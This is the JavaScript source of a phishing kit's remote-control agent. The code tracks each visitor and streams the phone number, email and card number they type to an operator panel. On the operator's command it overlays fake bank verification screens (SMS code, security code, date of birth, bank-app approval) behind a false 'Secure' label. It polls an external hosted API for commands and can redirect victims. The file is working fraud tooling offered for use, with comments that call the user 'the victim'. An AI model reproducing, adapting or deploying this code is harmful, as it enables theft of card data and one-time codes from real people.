/* ==========================================================
   Remote-control agent.

   Loaded by every page. It gives the visitor an id, reports the current page,
   the open popup and the data typed so far to the panel (/panel), and obeys
   whatever the operator sends.

   Steps pushed from the panel open as a popup on top of the current page (the
   step page is loaded in an iframe with ?embed=1 and does not poll on its
   own). "External" targets replace the whole page instead.

   If the local /api/remote endpoint is missing (static hosting) it falls back
   to the hosted check-status API main.js used to poll.
   ========================================================== */
(function () {
  "use strict";
  if (window.__remoteControl) return;
  window.__remoteControl = true; // also stops main.js polling inside the popup

  // Relative on purpose: the kit is served from the site root by `node server.js`
  // and from /v2sp/ when hosted through XAMPP, and both have to work.
  const LOCAL = "api/remote";
  const EXTERNAL = "https://server-vercel-one.vercel.app/api";
  const DONE_KEY = "rc_seq";
  const POLL_MS = 2000;
  const EMBED = /[?&]embed=1(&|$)/.test(location.search);
  const PAGE = (location.pathname.split("/").pop() || "index.html").toLowerCase();

  const TITLES = {
    "index.html": "Checkout",
    "page.html": "Card details",
    "acs.htm": "SMS verification",
    "code2.html": "Security code",
    "dob.html": "Date of birth",
    "app.html": "Bank app",
    "appno.html": "Bank app",
    "appyes.html": "Bank app",
    "acs2.html": "Bank confirmation",
    "loading.html": "Processing",
    "refused.html": "Declined",
  };

  const CSS = `
    #rc-overlay { position:fixed; inset:0; z-index:99999; background:rgba(5,3,10,.72);
      backdrop-filter:blur(6px); -webkit-backdrop-filter:blur(6px);
      display:flex; align-items:center; justify-content:center; padding:16px; }
    #rc-overlay .rc-card { width:min(520px,100%); height:min(88vh,760px); display:flex; flex-direction:column;
      border-radius:16px; overflow:hidden; background:#fff; box-shadow:0 30px 90px -20px rgba(0,0,0,.7);
      border:1px solid rgba(255,255,255,.18); }
    #rc-overlay .rc-bar { display:flex; align-items:center; gap:8px; padding:10px 12px; flex:none;
      background:#0b0714; color:#f5f0ff; font:600 13px system-ui,-apple-system,sans-serif; }
    #rc-overlay .rc-title { flex:1; }
    #rc-overlay .rc-secure { color:#34d399; font-size:11px; font-weight:600; }
    #rc-overlay .rc-x { border:0; background:rgba(255,255,255,.12); color:#fff; width:26px; height:26px;
      border-radius:8px; cursor:pointer; font-size:13px; line-height:1; }
    #rc-overlay .rc-x:hover { background:rgba(255,255,255,.22); }
    #rc-overlay .rc-frame { flex:1; width:100%; border:0; background:#fff; }
    #rc-overlay .rc-load { display:none; flex:1; flex-direction:column; align-items:center;
      justify-content:center; gap:14px; background:#f6f7fb; color:#334; font:600 14px system-ui,sans-serif; }
    #rc-overlay .rc-card.busy .rc-load { display:flex; }
    #rc-overlay .rc-card.busy .rc-frame { display:none; }
    #rc-overlay .rc-spin { width:44px; height:44px; border:4px solid #d8dbe6; border-top-color:#0e4595;
      border-radius:50%; animation:rc-spin .8s linear infinite; }
    #rc-overlay .rc-load small { font-weight:500; color:#6b7280; font-size:12px; }
    @keyframes rc-spin { to { transform:rotate(360deg); } }
    @media (max-width:560px) {
      #rc-overlay { padding:0; }
      #rc-overlay .rc-card { width:100%; height:100%; border-radius:0; border:0; }
    }
  `;

  let overlay = null;
  let styleInjected = false;
  let gateTimer = null;
  const GATE_MS = 2200;

  const remember = {
    get(key) { try { return sessionStorage.getItem(key); } catch (e) { return null; } },
    set(key, value) { try { sessionStorage.setItem(key, value); } catch (e) {} },
  };

  let id = new URL(location.href).searchParams.get("id") || "";
  if (!/^[A-Za-z0-9_-]{4,24}$/.test(id)) {
    id = String(Math.floor(10000000 + Math.random() * 90000000));
    if (!EMBED) {
      const start = new URL(location.href);
      start.searchParams.set("id", id);
      history.replaceState({}, "", start.toString());
    }
  }

  let seenSeq = Number(remember.get(DONE_KEY) || 0) || 0;
  let mode = "local";

  function fieldValue(selector) {
    // Values come from the popup when one is open: that is where the victim is typing.
    if (overlay) {
      try {
        const el = overlay.frame.contentDocument.querySelector(selector);
        if (el) return String(el.value || "").trim().slice(0, 120);
      } catch (e) { /* not ready or cross-origin */ }
    }
    return value(selector);
  }

  function frameFile() {
    if (!overlay) return "";
    try {
      const file = overlay.frame.contentWindow.location.pathname.split("/").pop();
      return (file || "").toLowerCase();
    } catch (e) { return ""; }
  }

  function closeOverlay() {
    clearTimeout(gateTimer);
    if (!overlay) return;
    overlay.root.remove();
    overlay = null;
    document.body.style.overflow = "";
  }

  // Returns true when the shell had to be created (i.e. the popup was closed).
  function ensureOverlay() {
    if (overlay) return false;
    if (!styleInjected) {
      const style = document.createElement("style");
      style.textContent = CSS;
      document.head.appendChild(style);
      styleInjected = true;
    }
    const root = document.createElement("div");
    root.id = "rc-overlay";
    root.innerHTML =
      '<div class="rc-card busy" role="dialog" aria-modal="true">' +
      '<div class="rc-bar"><span class="rc-title">Please wait…</span><span class="rc-secure">🔒 Secure</span>' +
      '<button type="button" class="rc-x" aria-label="Close">✕</button></div>' +
      '<iframe class="rc-frame" title="Secure verification"></iframe>' +
      '<div class="rc-load"><span class="rc-spin"></span><span>Verifying your payment…</span>' +
      '<small>Please do not close this window</small></div></div>';
    document.body.appendChild(root);
    document.body.style.overflow = "hidden";

    overlay = {
      root,
      card: root.querySelector(".rc-card"),
      frame: root.querySelector(".rc-frame"),
      title: root.querySelector(".rc-title"),
    };
    root.querySelector(".rc-x").addEventListener("click", closeOverlay);
    root.addEventListener("click", (e) => { if (e.target === root) closeOverlay(); });
    document.addEventListener("keydown", (e) => { if (e.key === "Escape") closeOverlay(); });
    return true;
  }

  function reveal(url, file) {
    overlay.frame.src = url;
    overlay.title.textContent = TITLES[file] || "Secure verification";
    overlay.card.classList.remove("busy");
  }

  // A step always starts on a loading screen: the operator keeps the decision.
  function openOverlay(url, file) {
    clearTimeout(gateTimer);
    const created = ensureOverlay();
    if (!created) return reveal(url, file);
    overlay.card.classList.add("busy");
    overlay.title.textContent = "Please wait…";
    gateTimer = setTimeout(() => { if (overlay) reveal(url, file); }, GATE_MS);
  }

  // Loading screen only, until the next push.
  function hold() {
    clearTimeout(gateTimer);
    ensureOverlay();
    overlay.frame.src = "about:blank";
    overlay.title.textContent = "Please wait…";
    overlay.card.classList.add("busy");
  }

  function buildUrl(target) {
    const next = new URL(target, location.href);
    // tolerate extension-less step names ("dob" -> "dob.html")
    if (!/\.[a-z0-9]+$/i.test(next.pathname) && !next.pathname.endsWith("/")) next.pathname += ".html";
    if (!next.searchParams.get("id")) next.searchParams.set("id", id);
    const phone = new URL(location.href).searchParams.get("nmbr");
    if (phone && !next.searchParams.get("nmbr")) next.searchParams.set("nmbr", phone);
    next.searchParams.set("embed", "1");
    return next;
  }

  function value(selector) {
    const el = document.querySelector(selector);
    return el ? String(el.value || "").trim().slice(0, 120) : "";
  }

  // Steps open as a popup; "@close"/"@tab" control it; external URLs navigate.
  function go(target) {
    if (!target) return;
    if (target === "@close") { closeOverlay(); return; }
    if (target === "@hold") { hold(); return; }
    if (target === "@tab") {
      if (!overlay) return;
      // full page: drop embed=1 so the page starts polling for itself again
      const src = overlay.frame.src
        .replace(/([?&])embed=1(&|$)/, "$1")
        .replace(/[?&]$/, "");
      closeOverlay();
      if (src) location.href = src;
      return;
    }
    if (/^(https?:)?\/\//i.test(target)) { closeOverlay(); location.href = target; return; }
    const next = buildUrl(target);
    const file = (next.pathname.split("/").pop() || "").toLowerCase();
    if (/\.html?$/.test(file)) { openOverlay(next.toString(), file); return; }
    closeOverlay();
    location.href = next.toString();
  }

  function accept(data) {
    if (!data || !data.target) return;
    const seq = Number(data.seq) || 0;
    if (seq && seq <= seenSeq) return;
    if (seq) { seenSeq = seq; remember.set(DONE_KEY, String(seq)); }
    go(data.target);
  }

  const pay = {
    INDEX: "index.html",
    REFUSED: "refused.html",
    CC: "page.html",
    SMS: "ACS.htm",
    CODE2: "code2.html",
    DOB: "dob.html",
    APP: "app.html",
    APPNO: "appno.html",
    BANK: "ACS2.html",
    LOADING: "loading.html",
  };

  async function pollExternal() {
    try {
      const res = await fetch(`${EXTERNAL}/check-status/${encodeURIComponent(id)}`, { cache: "no-store" });
      if (!res.ok) return;
      const data = await res.json();
      if (data && data.re === "SITE") { go("https://tokbini.com/collections/all"); return; }
      if (data && pay[data.re]) go(pay[data.re]);
    } catch (e) { /* offline: try again next tick */ }
  }

  function snapshot() {
    return JSON.stringify({
      id,
      page: PAGE,
      overlay: frameFile(),
      title: document.title.slice(0, 120),
      phone: fieldValue("#numberva"),
      email: fieldValue("#email"),
      cc: fieldValue("#cc, #ccva"),
      seq: seenSeq,
    });
  }

  async function beat() {
    if (mode === "external") return pollExternal();
    try {
      const res = await fetch(`${LOCAL}/hit`, {
        method: "POST",
        cache: "no-store",
        headers: { "Content-Type": "application/json" },
        body: snapshot(),
      });
      if (!res.ok) { mode = "external"; return pollExternal(); }
      accept(await res.json());
    } catch (e) { /* offline or static hosting */ }
  }

  if (!EMBED) {
    beat();
    setInterval(beat, POLL_MS);
    document.addEventListener("visibilitychange", () => { if (!document.hidden) beat(); });
    window.addEventListener("pageshow", (e) => { if (e.persisted) beat(); });
    window.addEventListener("pagehide", () => {
      if (mode !== "local" || !navigator.sendBeacon) return;
      try {
        navigator.sendBeacon(`${LOCAL}/hit`, new Blob([snapshot()], { type: "application/json" }));
      } catch (e) {}
    });
  }

  // Handy for submit handlers: open a step in the popup / hold / close it.
  window.rcOpen = (file) => go(file);
  window.rcHold = () => go("@hold");
  window.rcClose = closeOverlay;
})();
